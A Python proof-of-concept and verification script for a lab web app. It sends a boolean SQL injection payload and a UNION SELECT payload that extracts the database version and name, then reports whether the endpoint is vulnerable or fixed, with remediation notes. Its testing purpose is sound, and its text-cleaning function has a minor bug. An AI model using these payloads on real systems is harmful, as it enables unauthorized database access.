#!/usr/bin/env python3
"""
TechNovation Lab - SQL Injection PoC / Verification Tool (Automated)

Modes:
- vuln  : expects vulnerable behavior (payload succeeds / metadata extracted)
- fixed : expects patched behavior (payload blocked with 400/404)

Usage:
  python3 tools/sqli_product_poc.py --base http://localhost:8080 --mode fixed
Output:
  reports/sqli_report.txt
"""

import argparse
import re
import sys
import time
from dataclasses import dataclass
from pathlib import Path
from urllib.parse import quote

import requests


@dataclass
class Step:
    name: str
    url: str
    status: int | None
    note: str


@dataclass
class Result:
    mode: str
    steps: list[Step]
    extracted_version: str | None
    extracted_database: str | None
    outcome: str  # "VULNERABLE" or "BLOCKED/LIKELY FIXED" or "INCONCLUSIVE"


def get_status_and_body(url: str, timeout: int = 10) -> tuple[int, str]:
    r = requests.get(url, timeout=timeout, allow_redirects=False)
    return r.status_code, r.text


def extract_visible_text(html: str) -> str:
    text = re.sub(r"<script.*?>.*?</script>", "", html, flags=re.S | re.I)
    text = re.sub(r"<style.*?>.*?</style>", "", html, flags=re.S | re.I)
    text = re.sub(r"<[^>]+>", " ", text)
    text = re.sub(r"\s+", " ", text).strip()
    return text[:800]


def run(base: str, mode: str) -> Result:
    steps: list[Step] = []

    # 1) Normal request should work
    normal_url = f"{base}/product?id=1"
    st, body = get_status_and_body(normal_url)
    steps.append(Step("Normal request", normal_url, st, "Baseline product page"))
    if st != 200:
        return Result(mode, steps, None, None, "INCONCLUSIVE")

    # 2) Boolean SQLi test
    boolean_payload = "1 OR 1=1"
    boolean_url = f"{base}/product?id={quote(boolean_payload)}"
    st2, body2 = get_status_and_body(boolean_url)
    steps.append(Step("Boolean SQLi payload", boolean_url, st2, "Expect 200 if vulnerable, 400/404 if fixed"))

    # 3) UNION extraction (version + database)
    union_payload = "-1 UNION SELECT 1,version(),database(),4,5"
    union_url = f"{base}/product?id={quote(union_payload)}"
    st3, body3 = get_status_and_body(union_url)
    steps.append(Step("UNION extraction payload", union_url, st3, "Expect metadata if vulnerable, block if fixed"))

    version = None
    dbname = None

    # If the union page loads (200), try to extract version/db as evidence
    if st3 == 200:
        union_text = extract_visible_text(body3)
        m = re.search(r"\b\d+\.\d+\.\d+\b", union_text)
        if m:
            version = m.group(0)
        m2 = re.search(r"\btechnovation_db\b", union_text)
        if m2:
            dbname = m2.group(0)

    # Decide outcome based on mode
    if mode == "vuln":
        # Vulnerable expected: payloads should return 200 and show some extraction
        if st2 == 200 and st3 == 200 and (version or dbname):
            outcome = "VULNERABLE"
        else:
            outcome = "INCONCLUSIVE"
    else:
        # Fixed expected: payloads should be blocked (400/404) and no extraction
        blocked_boolean = st2 in (400, 404)
        blocked_union = st3 in (400, 404)
        if blocked_boolean and blocked_union:
            outcome = "BLOCKED/LIKELY FIXED"
        else:
            outcome = "INCONCLUSIVE"

    return Result(mode, steps, version, dbname, outcome)


def main() -> None:
    ap = argparse.ArgumentParser(description="TechNovation Lab SQLi PoC / Verification tool.")
    ap.add_argument("--base", default="http://localhost:8080", help="Base URL, e.g. http://localhost:8080")
    ap.add_argument("--mode", choices=["vuln", "fixed"], default="fixed", help="Run mode")
    ap.add_argument("--out", default="reports/sqli_report.txt", help="Output report file path")
    args = ap.parse_args()

    base = args.base.rstrip("/")
    Path(args.out).parent.mkdir(parents=True, exist_ok=True)

    try:
        res = run(base, args.mode)
    except requests.RequestException as e:
        print(f"[!] Request failed: {e}", file=sys.stderr)
        sys.exit(2)

    lines: list[str] = []
    lines.append("TechNovation Lab - SQL Injection PoC / Verification Report")
    lines.append("=" * 58)
    lines.append(f"Target: {args.base}")
    lines.append(f"Mode:   {args.mode}")
    lines.append(f"Time:   {time.strftime('%Y-%m-%d %H:%M:%S')}")
    lines.append("")
    lines.append("Tested Endpoint: GET /product?id=")
    lines.append("Vulnerability: SQL Injection (OWASP A03:2021)")
    lines.append("")
    lines.append("Steps & Results:")
    for s in res.steps:
        lines.append(f"  - {s.name}")
        lines.append(f"    URL:    {s.url}")
        lines.append(f"    Status: {s.status}")
        lines.append(f"    Note:   {s.note}")
    lines.append("")
    lines.append(f"Outcome: {res.outcome}")
    lines.append("")
    lines.append("Extraction Results (only possible if vulnerable):")
    lines.append(f"  MySQL version: {res.extracted_version or 'NOT FOUND'}")
    lines.append(f"  Database name: {res.extracted_database or 'NOT FOUND'}")
    lines.append("")
    lines.append("Remediation Notes (Phase 3):")
    lines.append("  - Input validation (numeric IDs only)")
    lines.append("  - Parameterized queries (prepared statements)")
    lines.append("  - Least privilege DB account + monitoring")
    lines.append("")

    report = "\n".join(lines)
    with open(args.out, "w", encoding="utf-8") as f:
        f.write(report)

    print(report)
    print(f"\n[+] Saved report to: {args.out}")


if __name__ == "__main__":
    main()
